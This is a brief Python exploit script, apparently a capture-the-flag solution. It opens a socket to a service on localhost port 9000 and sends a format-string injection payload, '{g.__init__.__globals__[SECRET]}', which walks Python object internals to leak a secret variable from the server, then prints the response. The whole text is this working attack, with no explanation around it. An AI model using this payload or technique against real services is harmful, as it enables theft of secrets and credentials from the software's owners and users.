import socket
s=socket.create_connection(('127.0.0.1',9000))
s.sendall(b'{g.__init__.__globals__[SECRET]}\n')
s.settimeout(5)
o=b''
while (d:=s.recv(4096)): o+=d
print(o)